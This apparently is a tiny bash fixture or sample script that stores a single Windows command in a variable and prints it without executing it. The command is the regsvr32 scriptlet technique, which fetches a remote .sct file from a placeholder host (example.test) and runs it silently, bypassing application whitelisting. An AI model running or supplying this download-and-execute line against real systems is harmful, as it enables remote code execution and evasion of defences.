#!/bin/bash
l='regsvr32 /s /n /i:http://example.test/a.sct scrobj.dll'
printf '%s' "$l"
